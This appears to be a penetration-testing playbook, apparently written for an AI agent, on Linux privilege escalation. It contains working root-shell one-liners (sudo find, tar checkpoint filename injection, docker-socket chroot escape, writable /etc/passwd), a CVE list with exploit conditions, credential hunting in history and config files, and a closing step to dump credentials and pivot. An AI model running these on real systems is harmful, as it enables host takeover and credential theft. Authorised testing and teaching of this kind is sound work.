
# Linux Privesc — Foothold Enumeration & Local Privilege Escalation to Root

Scope/ROE and severity caveats: see `skill_load('internal-methodology')`. File-specific: kernel
exploits are crash-prone against fragile targets; recovered SSH keys/DB creds need
careful handling.

**Family boundary**: *local* privesc on a single host. Leaving a container, and escalating within a cluster,
→ `containers-methodology`. Remote access *to* the host
→ `skill_ref('internal-methodology', 'remote-access')`/`skill_ref('internal-methodology', 'file-services')`.

## Enumeration

Automated tooling first, manual spot-checks to confirm or when tooling
isn't available:

```bash
# Serve from the pod's staged copy — never fetch from the internet (target or pod).
# Staged paths (operator's exegol-resources mount; check with ls, hand back if absent):
#   /opt/resources/linux/linPEAS/linpeas.sh
#   /opt/resources/linux/linux-smart-enumeration.sh
#   /opt/resources/linux/linux-exploit-suggester.sh
# Serve over your booked http listener port (`skill_ref('internal-methodology', 'c2-shells')` → File Transfer),
# then run on the target:
./linpeas.sh -a > linpeas_out.txt          # broadest coverage, color-coded; -a: heavier/slower checks
./lse.sh -l 2                             # linux-smart-enumeration — tiered verbosity, lighter footprint
./linux-exploit-suggester.sh              # kernel/OS version vs known-CVE exploit list
```

Manual spot-checks:

```bash
sudo -n -l                                 # sudo rights; without a NOPASSWD entry sudo wants the password (-n: never prompts)
id; groups                                 # group membership — docker/disk/adm groups are privesc-relevant
find / -perm -4000 -type f 2>/dev/null     # SUID binaries
find / -perm -2000 -type f 2>/dev/null     # SGID binaries
getcap -r / 2>/dev/null                    # binaries with capabilities set
crontab -l; cat /etc/crontab; ls -la /etc/cron.*
cat /etc/passwd | grep -v nologin          # accounts with an interactive shell
uname -a; cat /etc/os-release              # kernel/OS version, for exploit-suggester cross-reference
```

A SUID binary, sudo rule, root cron line or capability on a binary listed in GTFOBins, in the column for that route, is a direct escalation path (`find . -exec /bin/sh -p \; -quit`).

## Sudo Misconfiguration Abuse

**NOPASSWD entries** for a GTFOBins-listed binary are a direct root shell:
```bash
sudo /usr/bin/find . -exec /bin/sh \; -quit    # if `find` is NOPASSWD in sudoers
```

**Environment through the rule** — if `sudo -l` shows `env_keep+=LD_PRELOAD`/`LD_LIBRARY_PATH`, or the
rule is tagged `SETENV` or names `ALL` (which implies it), pass the variable on sudo's own command line
(`sudo LD_PRELOAD=/path/preload.so /allowed/binary`): a shared object with a constructor runs as root.
`env_reset` turned off is not enough: `LD_*` is still stripped. Package managers reached through a rule run
hooks of their own: `skill_ref('linux-host-methodology', 'linux-service-privesc')`.

**Wildcards in sudoers rules** — `*` in an argument list matches spaces and `/`, so extra flags and other
paths fit inside it. In the command's own path, and in `sudoedit` arguments, it does not match `/`.

**Known sudo CVEs** — always worth checking `sudo -V` version against:

| CVE | Name | Mechanism |
|---|---|---|
| CVE-2021-3156 | Baron Samedit | Heap overflow in `sudoedit -s`/command-line parsing; root shell without needing any sudo rule for the current user |
| CVE-2019-14287 | | `sudo -u#-1` (or any nonexistent UID) bypasses a `!root` exclusion in a sudoers rule, running as UID 0 |
| CVE-2023-22809 | | `sudoedit` `-e`/`EDITOR` argument injection — inject extra file paths in a restricted `sudoedit` rule |

**Root with no rule for this host** — *assumption:* an account no sudoers line names here gets nothing from
sudo. The setuid binary parses options and loads files around the policy check, so an option that changes
where it looks (`-R`/`--chroot`, upstream 1.9.14 to 1.9.17) or which host's rules apply (`-h`/`--host`, up to
1.9.17) skipped it; both are fixed in 1.9.17p1. *Test:*

```bash
sudo -V | head -1
sudo -n -R woot woot          # runs nothing; "sudo: woot: No such file or directory" = -R acted before the policy check
sudo -n -l -h <OTHER_HOST>    # rules this account has for another host; listing them is normal
```
A patched build asks for a password first (`-n`: "a password is required") or answers "you are not permitted
to use the -R option". Never type a guess: failures are logged and can lock the account. For `-h` you need a
rule scoped to another host (a shared sudoers file, LDAP, SSSD). *Proof:* `id` as root on an approved host.
*Not it:* a distro package that carries the fix under an older version string.

## Cron / PATH Hijacking

**Writable cron scripts** — if a root-owned cron job invokes a script the
current user can write to, edit it directly and wait for the next run:

```bash
cat /etc/crontab; ls -la /etc/cron.d/ /etc/cron.daily/
find / -writable -path '*cron*' 2>/dev/null
```

**Relative-path / PATH-hijacking cron entries** — a cron job invoking a
binary by name (not full path) with a `PATH` that includes a
world-writable directory before the real binary's location lets a
same-named malicious binary be picked up instead:

```bash
echo $PATH                                  # check for writable dirs early in PATH
cat /etc/crontab | grep PATH                # cron's own PATH, may differ from the interactive shell's
```

**Wildcard argument injection** — `tar`/`rsync`/`chown` invoked with a
glob (`tar czf backup.tar *`) in a directory the current user can write
to lets crafted filenames be interpreted as command flags. For `tar`, files named `--checkpoint=1` and
`--checkpoint-action=exec=sh shell.sh` run `shell.sh` when the job expands the glob.

`getcap -r / 2>/dev/null` surfaces capable binaries (GTFOBins' capabilities column): `cap_setuid` assumes
root, `cap_dac_override` reads and writes any file, `cap_sys_admin` is close to root.

## Writable /etc/passwd / /etc/shadow

If `ls -l` shows either writable, a UID-0 line (hash from `openssl passwd`) is root; a `state-change` with
the original line recorded.

## Kernel Exploits

Correlate `uname -a` against the target CVE's affected kernel range
before attempting — these are crash-prone against unpatched-but-fragile
targets; flag as exploitative before running even within scope.

| CVE | Name | Notes |
|---|---|---|
| CVE-2022-0847 | Dirty Pipe | Kernel 5.8–5.16.11; overwrite read-only file contents via a crafted pipe, no write permission needed |
| CVE-2016-5195 | Dirty COW | Long-lived race condition in copy-on-write handling, broad kernel-version applicability |
| CVE-2021-4034 | PwnKit | `pkexec` (polkit) argument-parsing OOB write; near-universal on unpatched systems since polkit is nearly always installed, no special privilege needed to trigger; patched broadly in January 2022 |
| CVE-2023-4911 | Looney Tunables | Buffer overflow in `ld.so`'s GLIBC_TUNABLES env handling — userland privesc via SUID binaries, kernel-independent (glibc ≤2.38 era); trigger needs any SUID binary present |
| CVE-2023-0386 | OverlayFS | Copy-up of a SUID file from an overlayfs lower layer to an unprivileged user's upper layer; kernels 5.11–6.2 era, needs unprivileged user namespaces (userns check below) |
| CVE-2024-1086 | nf_tables UAF | Use-after-free in nftables verdict handling; the public exploit covers 5.14–6.6 (fixed in 5.15.149, 6.1.76, 6.6.15), needs unprivileged user+net namespaces (userns check below); high reliability when the window matches. From a container it reaches the host kernel only where `unshare -Urn` works inside it: test that first |
| CVE-2024-0582 | io_uring | UAF: a provided-buffer ring mapped with `mmap` stays mapped after it is unregistered (6.4 up to the fix in 6.6.5; Ubuntu 6.5.0-21); requires io_uring not disabled (`sysctl kernel.io_uring_disabled`) |
| — | DirtyCred | A technique, not a bug: swaps an unprivileged kernel credential for a privileged one through some heap memory bug. Nothing to match by itself; look for the CVE underneath |
| CVE-2023-2640 / CVE-2023-32629 | GameOver(lay) | Ubuntu's own OverlayFS changes skip the permission check on privileged extended attributes (file capabilities); fixed via USN-6260-1 and related — match the distro kernel package version, not just `uname -a` |
| CVE-2023-32233 | nf_tables anonymous-set UAF | Use-after-free in nf_tables handling anonymous sets; broad ~5.1–6.3 window on affected builds; needs unprivileged user+net namespaces to reach CAP_NET_ADMIN (userns check below) |
| CVE-2024-48990–48992 | needrestart | Local privesc via env/PYTHONPATH injection in needrestart < 3.8 (Qualys; USN-7117-1) — userland, not kernel: check `needrestart --version` / `dpkg -l needrestart` |
| CVE-2024-21626 | runc "Leaky Vessels" | Leaked-fd container breakout, runc ≤ 1.1.11, fixed in 1.1.12 (GHSA-xr7r-f8xq-vfvv) — check `runc --version` |

### What gates a kernel path: userns, eBPF, io_uring

Ubuntu 24.04 (23.10 as an option) restricts unprivileged user namespaces through AppArmor: an unconfined
program gets a namespace with no usable capability unless its profile grants `userns,`. *Test, any user; the
link lives in a throwaway network namespace:*

```bash
sysctl kernel.apparmor_restrict_unprivileged_userns kernel.apparmor_restrict_unprivileged_unconfined \
  kernel.unprivileged_userns_clone user.max_user_namespaces 2>/dev/null     # a missing key = that control is absent
unshare -Urn ip link add dum0 type dummy && echo "capability inside userns"
grep -rl 'userns,' /etc/apparmor.d/                                         # profiles allowed to
busybox sh -c '/usr/bin/unshare -Urn ip link add dum0 type dummy && echo "allowed through busybox"'
aa-exec -p "<PROFILE_FROM_GREP>" -- unshare -Urn ip link add dum0 type dummy && echo "allowed through a profile"
```

*Proof:* the capability works by any of the three; report that, not the sysctl. On 24.04 the plain line fails
already in `unshare` (`write failed /proc/self/uid_map`). That alone does not close the kernel rows: an
allowed program that runs others (busybox, or `aa-exec` while `apparmor_restrict_unprivileged_unconfined` is
0) gets round it. *Not it:* all three refused.

`sysctl kernel.unprivileged_bpf_disabled` non-zero leaves eBPF to `CAP_BPF` or root. `kernel.io_uring_disabled`
at 0, or missing (kernels before 6.6), exposes io_uring to everyone, also inside a seccomp sandbox whose
filter blocks `openat` or `connect` but not `io_uring_setup`: ring operations are not system calls, so the
filter never sees them.

Distro *package* versions (`dpkg -l`, `rpm -qa`, `needrestart --version`, `runc --version`, `sudo -V`,
`pkexec --version`) gate the userland rows as `uname -a` gates the kernel ones. A version that matches a row,
or one no row covers, goes to the `cve` helper for the version-specific PoC
(`skill_load('internal-methodology')` → Version-specific vulnerabilities).

## Credential Hunting

```bash
cat ~/.bash_history ~/.zsh_history 2>/dev/null
grep -ril "password" /etc /opt /var/www 2>/dev/null | head -50    # config files with embedded creds
```
SSH keys, agents and certificates: `references/linux-ssh-creds.md`. Tool token files, other users'
process arguments, browser stores: `references/linux-cred-stores.md`.

## Container Runtimes

Landed inside a container → `skill_ref('containers-methodology', 'docker-fingerprint')`: it reads the
isolation and picks the way out (sockets, privileged, capabilities, host mounts).

**On the host, a runtime socket is root** — *assumption:* only `docker.sock` and the `docker` group matter.
Every root runtime's control socket starts containers as root: containerd, CRI-O, rootful Podman, and the
copies k3s and microk8s keep elsewhere. Read-only check, then the escape as a gated step:

```bash
find /run /var/snap -type s -name '*.sock' -ls 2>/dev/null                 # who can write which
curl --unix-socket /var/run/docker.sock http://localhost/info
docker -H unix:///var/run/docker.sock run -v /:/mnt --rm -it <LOCAL_IMAGE> chroot /mnt sh   # escape: starts a container
```
The other runtimes' probe and escape: `skill_ref('containers-methodology', 'docker-sockets-registry')`
("Which socket, whose authority"). *Not it:* a rootless engine's socket under `/run/user/<uid>` grants that
user only.

## Next steps

Once root is achieved, dump credentials (SSH keys, `/etc/shadow`, any
config-embedded creds — see Credential Hunting above) and hand off to
`skill_ref('internal-methodology', 'pivot-ligolo-chisel')` to pivot from this host onward. Harvested-
credential handling notes and severity framing → `skill_load('internal-methodology')`.
